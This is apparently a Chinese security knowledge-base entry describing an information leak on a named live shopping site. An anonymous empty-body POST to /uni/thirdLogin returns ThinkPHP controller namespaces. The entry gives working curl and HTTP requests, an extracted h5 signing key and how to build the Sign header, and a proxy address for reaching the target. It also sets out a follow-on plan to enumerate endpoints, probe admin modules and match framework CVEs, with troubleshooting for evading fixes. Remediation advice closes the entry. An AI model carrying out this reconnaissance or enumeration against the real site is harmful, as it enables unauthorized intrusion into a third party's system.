# buy.lkami.cn /uni/thirdLogin 匿名空体回显 ThinkPHP 完整命名空间

## 0. 一句话原理

`POST /uni/thirdLogin` 传入空 JSON `{}` 时，服务端没有把「方法不存在」处理成通用错误页，
而是把 ThinkPHP 的**内部控制器全名 + 方法名**直接拼进用户可见 JSON：

```
{"code":400,"msg":"method not exists:app\controller\h5\v1\user\Member->thirdlogin()"}
```

暴露：框架（ThinkPHP 5/6）、模块层级（`h5` / `v1` / `user`）、控制器名（`Member`）、方法名（`thirdlogin`）。
匿名即可取得，零业务数据。

## 1. 前置条件

- 目标公网可达：`https://buy.lkami.cn`。
  **出口要求**：本任务实测平台默认出口对该目标 TLS 不通，需国内 HTTP 代理出口
  （例：`http://219.148.171.178:9445`），Python 用 `requests(trust_env=False)` 并显式指定代理。
- 匿名会话：`GET /` 即下发 `Set-Cookie: KSSID=<32 位 hex>`，可无限再生，无需账号。
- h5 签名头三件：`Sign` + `timestamp`（当前 unix 秒）+ `Form-Where: h5`。
  - 签名 KEY 从 h5 bundle 静态提取（本环境 `18a3257675b85febdfcdd83e7150c0b9`；**随构建轮换，必须现取**）。
  - `Sign` 是由 `'h5' + KEY` 与 unix 秒做多轮 md5 链得到的（形如四段链，末段再接 ts）。
    **实现时直接照抄 bundle 里的 sign 生成函数，不要手推层次**；换构建后旧算法会失效。
- 无需任何账号 / 口令 / 身份 Cookie。

## 2. 复现步骤

### 2.1 取匿名 KSSID

```bash
curl -sk --proxy http://<国内代理> -D - -o /dev/null https://buy.lkami.cn/
# HTTP/1.1 200 OK
# Set-Cookie: KSSID=d1a4bb9f166157f8ba44ca8c3ff67ce7; expires=...; path=/
# Content-Type: text/html; charset=utf-8
# Content-Length: 33501
```

### 2.2 主判据：空体 POST /uni/thirdLogin

```http
POST /uni/thirdLogin HTTP/1.1
Host: buy.lkami.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
X-Requested-With: XMLHttpRequest
Referer: https://buy.lkami.cn/
Origin: https://buy.lkami.cn
Sign: <h5 签名：'h5'+KEY 与 unix 秒的多轮 md5 链>
timestamp: <当前 unix 秒>
Form-Where: h5
Cookie: KSSID=<上一步取得的匿名会话>
Content-Type: application/json;charset=UTF-8

{}
```

期望响应：

```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 90

{"code":400,"msg":"method not exists:app\\controller\\h5\\v1\\user\\Member->thirdlogin()"}
```

### 2.3 阴性对照（必做）

```bash
# 不存在的控制器/路由
curl -sk --proxy http://<国内代理> -X POST "https://buy.lkami.cn/uni/zzq83946_no_such_ctl/index" ...
# → 404 / 0B

curl -sk --proxy http://<国内代理> -X POST "https://buy.lkami.cn/uni/getNoticeSetting" ...
# → 404 / 0B
```

同批 53 发里只有 `/uni/thirdLogin` 这一条回显命名空间；404/0B 说明该站对不存在的路由是显式 404，
本条的 200+90B JSON 不是 SPA 兜底、也不是通配回显。

## 3. 判据（缺一不可）

1. HTTP `200`，`Content-Type: application/json`，响应体约 **90B**；
2. body 中 `msg` 含完整 PHP 命名空间形态：`app\controller\<模块>\<版本>\<控制器>-><方法>()`；
3. 不存在的 `/uni/*` 路由返回 `404 / 0B`（阴性对照成立）；
4. 同一会话、同一出口重复请求可稳定复现（非偶发）。

## 4. 泄漏价值 / 后续利用

1. **框架确认**：`app\controller\<模块>\<版本>\<控制器>` 是 ThinkPHP 5/6 的典型目录结构，可直接对照框架 CVE 清单。
2. **模块层级暴露**：`h5 / v1 / user` 全暴露 → 可类推其他模块名（`front` / `admin` / `manage` / `api`）与其他控制器名。
3. **方法名暴露**：`thirdlogin` 说明存在大小写不敏感的第三方登录 action，可作为 action 枚举起点。
4. **存在性 oracle**：同批已验证「存在的 action → 200 + JSON 业务错误」vs「不存在的路由 → 404/0B」是可靠的 action 是否存在判据，
   可批量枚举 `/uni/<action>` 与其他模块前缀，再对命中项逐个做鉴权测试。
5. 与同站其他面组合：`/addons/<plugin>/<method>` 插件分发器、`/template/admin/` 后台静态包可并行测绘（见 kb#27549 / kb#27531）。

## 5. 边界

- 本条只发送了空体 `{}`，无任何凭据、无写操作、未读取任何业务数据；
- 属于框架信息泄露（low），单独不构成入侵，只作为后续枚举与 CVE 定向的输入；
- 不要用该端点做口令尝试；它没有认证语义。

## 6. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 401/签名错误 / 空响应 | 缺 `Sign` / `timestamp` / `Form-Where: h5`，或 Sign 算法不对 | 从 h5 bundle 现取 KEY 与 sign 函数；四个头一起带 |
| `000` / TLS EOF | 出口不对（平台默认代理对该目标 TLS 不通） | 换国内 HTTP 代理出口，`requests(trust_env=False)` + 显式 proxies |
| 404 / 0B | 路由名拼错，或该构建已改路径 | 从前端 bundle grep `/uni/` 重新提取真实 action 列表 |
| 200 但只回「系统错误」/通用文案 | 目标更新后统一了异常处理 | 换其他触发点（参数类型错误、数组入参）继续探测 |
| 200 但 body 是 HTML | 打到 SPA 兜底页 | 检查 `Content-Type` 是否为 `application/json` |
| Sign 过了但 code 变了 | 方法名大小写/命名空间变化 | 以回显为准，重新整理 action 字典 |

## 7. 修复建议

1. 生产环境关闭框架 debug / 详细异常；
2. 统一异常处理器：对外只返回通用错误码与 request-id，禁止把类名、命名空间、方法名、文件路径写进响应；
3. 对不存在的控制器/方法统一返回 404，避免形成 action 存在性 oracle；
4. 前端签名 KEY 不应视为秘密（可被静态提取），服务端仍需真正的身份鉴权。